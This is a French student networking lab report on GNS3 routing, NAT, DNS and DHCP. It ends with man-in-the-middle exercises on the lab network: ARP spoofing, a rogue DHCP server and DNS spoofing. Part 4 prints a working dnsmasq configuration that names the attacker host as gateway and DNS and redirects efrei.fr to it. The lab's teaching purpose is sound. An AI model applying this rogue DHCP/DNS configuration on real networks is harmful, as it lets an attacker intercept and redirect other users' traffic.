# TP – Routage inter-LAN (Cisco / GNS3)

## Vérifications et preuves

---

### 5.1 Ping intra-LAN

**LAN1**

```bash
node1.tp2> ping 10.2.1.12

84 bytes from 10.2.1.12 icmp_seq=1 ttl=64 time=0.541 ms
84 bytes from 10.2.1.12 icmp_seq=2 ttl=64 time=0.800 ms

```

**LAN2**

```bash
node3.tp2> ping 10.2.2.12

84 bytes from 10.2.2.12 icmp_seq=1 ttl=64 time=0.921 ms
84 bytes from 10.2.2.12 icmp_seq=2 ttl=64 time=0.859 ms
```

---

### 5.2 Ping inter-LAN 

```bash
node1.tp2> ping 10.2.2.11

84 bytes from 10.2.2.11 icmp_seq=1 ttl=63 time=43.097 ms
84 bytes from 10.2.2.11 icmp_seq=2 ttl=63 time=20.181 ms

node4.tp2> ping 10.2.1.12

84 bytes from 10.2.1.12 icmp_seq=1 ttl=63 time=33.455 ms
84 bytes from 10.2.1.12 icmp_seq=2 ttl=63 time=16.468 ms
```

tout marche :p

---

## 7️⃣ Capture Wireshark



**📁 Fichier fourni :**
[p1_routed_ping.pcapng](./p1_routed_ping.pcapng)


---


# PARTIE 2 — Accès Internet (Routeur + NAT + DNS + DHCP)


## 1. Accès internet routeur

#### Vérification

```cisco
r1.tp2.efrei#show ip int br
Interface                  IP-Address      OK? Method Status                Protocol
FastEthernet0/0            192.168.56.102  YES DHCP   up                    up      
FastEthernet1/0            10.2.1.254      YES NVRAM  up                    up      
FastEthernet1/1            unassigned      YES NVRAM  administratively down down    
FastEthernet2/0            10.2.2.254      YES NVRAM  up                    up      
FastEthernet2/1            unassigned      YES NVRAM  administratively down down    

```

---

### 🌞 Prouver que...

#### r1 peut ping internet

```cisco
r1.tp2.efrei#ping 1.1.1.1

Type escape sequence to abort.
Sending 5, 100-byte ICMP Echos to 1.1.1.1, timeout is 2 seconds:
!!!!!
Success rate is 100 percent (5/5), round-trip min/avg/max = 28/31/32 ms

```

#### Aucun client n'a internet pour le moment

Depuis `node1` :

```bash
node1.tp2> ping 1.1.1.1

1.1.1.1 icmp_seq=1 timeout
1.1.1.1 icmp_seq=2 timeout

```

---

### ➜ Wireshark this

**📁 Fichier fourni : [p1_no_nat.pcapng](./p1_no_nat.pcapng)**

---

## 2. Accès internet clients

---

### ➜ Configurer un NAT simpliste sur votre routeur

### 🌞 Proooooooooof or lie

Vérifier que toutes les machines peuvent désormais ping internet :

```bash
node1.tp2> ping 1.1.1.1

84 bytes from 1.1.1.1 icmp_seq=1 ttl=253 time=81.440 ms
84 bytes from 1.1.1.1 icmp_seq=2 ttl=253 time=53.535 ms

node3.tp2> ping 1.1.1.1   

84 bytes from 1.1.1.1 icmp_seq=1 ttl=253 time=50.074 ms
84 bytes from 1.1.1.1 icmp_seq=2 ttl=253 time=36.587 ms

```

---

### ➜ Wireshark this (NAT OK)


**📁 Fichier fourni : [p1_nat.pcapng](./p1_nat.pcapng)**

---

### ➜ Gimme the config !


**📁 Fichier fourni : [r1_running_config.txt](./r1_running_config.txt)**

---

## 3. Vrai accès internet clients (DNS)



---

### ➜ Configurer 1.1.1.1 comme serveur DNS sur tous les clients


---

### 🌞 Prove it

```bash
node1.tp2> ping efrei.fr
efrei.fr resolved to 51.210.229.203

84 bytes from 51.210.229.203 icmp_seq=1 ttl=253 time=32.541 ms
84 bytes from 51.210.229.203 icmp_seq=2 ttl=253 time=35.763 ms
84 bytes from 51.210.229.203 icmp_seq=3 ttl=253 time=33.527 ms
84 bytes from 51.210.229.203 icmp_seq=4 ttl=253 time=37.844 ms
```

---

## 4. DHCP again

### ➜ Ajouter une machine : `dhcp.tp2.efrei`

📌 Machine Rocky Linux dans LAN1

| Machine        | LAN1      
| -------------- | ---------- 
| dhcp.tp2.efrei | 10.2.1.253 

---

### ➜ Installer un serveur DHCP

Objectifs de configuration :

* Range : `10.2.1.100` → `10.2.1.200`
* Gateway fournie : `10.2.1.254`
* DNS fourni : `1.1.1.1`

---

### 🌞 Test test test : node5.tp2.efrei

Ajouter un nouveau VPCS `node5.tp2.efrei` dans LAN1.

#### Demander une IP en DHCP

```bash
node5.tp2> ip dhcp
D
DORA IP 10.2.1.164/24 GW 10.2.1.254

node5.tp2> 
node5.tp2> show ip

NAME        : node5.tp2[1]
IP/MASK     : 10.2.1.164/24
GATEWAY     : 10.2.1.254
DNS         : 1.1.1.1  
DHCP SERVER : 10.2.1.253
DHCP LEASE  : 43178, 43200/21600/37800
MAC         : 00:50:79:66:68:04
LPORT       : 20031
RHOST:PORT  : 127.0.0.1:20032
MTU         : 1500

node5.tp2> ping efrei.fr
efrei.fr resolved to 51.210.229.203

84 bytes from 51.210.229.203 icmp_seq=1 ttl=253 time=40.950 ms
84 bytes from 51.210.229.203 icmp_seq=2 ttl=253 time=36.736 ms

```

# PARTIE 3 — MITM entre clients et Internet (ARP spoofing & DHCP spoofing)

---

## 2. Machine attaquante

---

## 3. ARP spoofing

**📁 Fichier fourni : [p3_arp_mitm.pcap](./p3_arp_mitm.pcap)**

--- 

## 4. DHCP spoofing

---

# B. Proofs

## 🌞 Test test test : node6.tp2.efrei (DHCP rogue)

---

### 1) Demande d’adresse IP en DHCP (node6)

Commande utilisée sur `node6` :

```bash
node6> dhcp -r
DORA IP 10.2.1.234/24 GW 10.2.1.50

node6> show ip

NAME        : node6[1]
IP/MASK     : 10.2.1.234/24
GATEWAY     : 10.2.1.50
DNS         : 1.1.1.1  
DHCP SERVER : 10.2.1.50
DHCP LEASE  : 43002, 43200/21600/37800
MAC         : 00:50:79:66:68:05
LPORT       : 20036
RHOST:PORT  : 127.0.0.1:20037
MTU         : 1500

node6> ping efrei.fr
efrei.fr resolved to 51.210.229.203

84 bytes from 51.210.229.203 icmp_seq=1 ttl=254 time=19.171 ms
84 bytes from 51.210.229.203 icmp_seq=2 ttl=254 time=19.692 ms
```


## 🌞 Wireshark this (DHCP spoofing MITM)

### Objectif

Capturer le trafic depuis la machine attaquante pendant que `node6` ping `efrei.fr`

**📁 Fichier fourni : [p3_dhcp_mitm.pcap](./p3_dhcp_mitm.pcap)**

---

# TP2 Part4 — DNS Spoof

---

## 🌞 Préparer le DNS spoof

### Fichier de mapping DNS & conf dnsmasq

```bash
utsu@debutsu:/tmp$ cat dns_spoof_hosts 
10.2.1.50 efrei.fr

utsu@debutsu:/tmp$ cat dnsmasq.conf 
interface=enp0s9
listen-address=10.2.1.50
port=53
no-hosts
addn-hosts=/tmp/dns_spoof_hosts
no-resolv
server=1.1.1.1
server=8.8.8.8
dhcp-range=10.2.1.201,10.2.1.250,255.255.255.0,12h
dhcp-option=3,10.2.1.50
dhcp-option=6,10.2.1.50
```

## 🌞 S'assurer que c'est up & running

### 1) Vérification du process dnsmasq


```bash
utsu@debutsu:~$ ps -ef | grep dnsmasq
nobody      1919       1  0 12:43 ?        00:00:00 dnsmasq -C /tmp/dnsmasq.conf -q
utsu        1954    1531  0 12:45 pts/1    00:00:00 grep dnsmasq
utsu@debutsu:~$ sudo ss -lunp | grep dnsmasq
UNCONN 0      0            0.0.0.0:53         0.0.0.0:*    users:(("dnsmasq",pid=1919,fd=4))     
UNCONN 0      0               [::]:53            [::]:*    users:(("dnsmasq",pid=1919,fd=6))   
```


### 3) Résolution DNS légitime via 1.1.1.1



```bash
utsu@debutsu:/tmp$ dig @1.1.1.1 efrei.fr

; <<>> DiG 9.20.15-1~deb13u1-Debian <<>> @1.1.1.1 efrei.fr
; (1 server found)
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 24967
;; flags: qr rd ra; QUERY: 1, ANSWER: 1, AUTHORITY: 0, ADDITIONAL: 1

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 1232
;; QUESTION SECTION:
;efrei.fr.			IN	A

;; ANSWER SECTION:
efrei.fr.		3600	IN	A	51.210.229.203

;; Query time: 35 msec
;; SERVER: 1.1.1.1#53(1.1.1.1) (UDP)
;; WHEN: Wed Jan 21 12:52:32 CET 2026
;; MSG SIZE  rcvd: 53

```

### 4) Résolution DNS via le serveur local (dnsmasq)


```bash
utsu@debutsu:/tmp$ dig @127.0.0.1 efrei.fr

; <<>> DiG 9.20.15-1~deb13u1-Debian <<>> @127.0.0.1 efrei.fr
; (1 server found)
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 16832
;; flags: qr aa rd ra; QUERY: 1, ANSWER: 1, AUTHORITY: 0, ADDITIONAL: 1

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 1232
;; QUESTION SECTION:
;efrei.fr.			IN	A

;; ANSWER SECTION:
efrei.fr.		0	IN	A	10.2.1.50

;; Query time: 0 msec
;; SERVER: 127.0.0.1#53(127.0.0.1) (UDP)
;; WHEN: Wed Jan 21 12:52:36 CET 2026
;; MSG SIZE  rcvd: 53

```

---

## 🌞 Relance ton attaque DHCP spoof depuis la machine attaquante

### Modification de la configuration DHCP

```bash
dhcp-option=6,10.2.1.50
```

---

## 🌞 Test test test : node7.tp2.efrei

### 1) Récupération d’une IP via DHCP

```bash
PC7> ip dhcp
DDORA IP 10.2.1.235/24 GW 10.2.1.50

PC7> show ip

NAME        : PC7[1]
IP/MASK     : 10.2.1.235/24
GATEWAY     : 10.2.1.50
DNS         : 10.2.1.50  
DHCP SERVER : 10.2.1.50
DHCP LEASE  : 43194, 43200/21600/37800
MAC         : 00:50:79:66:68:06
LPORT       : 20040
RHOST:PORT  : 127.0.0.1:20041
MTU         : 1500
```

### 3) Ping efrei.fr

Commande :

```bash
PC7> ping efrei.fr
efrei.fr resolved to 10.2.1.50

84 bytes from 10.2.1.50 icmp_seq=1 ttl=64 time=1.681 ms
84 bytes from 10.2.1.50 icmp_seq=2 ttl=64 time=1.139 ms
84 bytes from 10.2.1.50 icmp_seq=3 ttl=64 time=0.964 ms
```

---

## 📁 Capture :p

**📁 Fichier fourni : [part4_dns_spoof.pcap](./part4_dns_spoof.pcap)**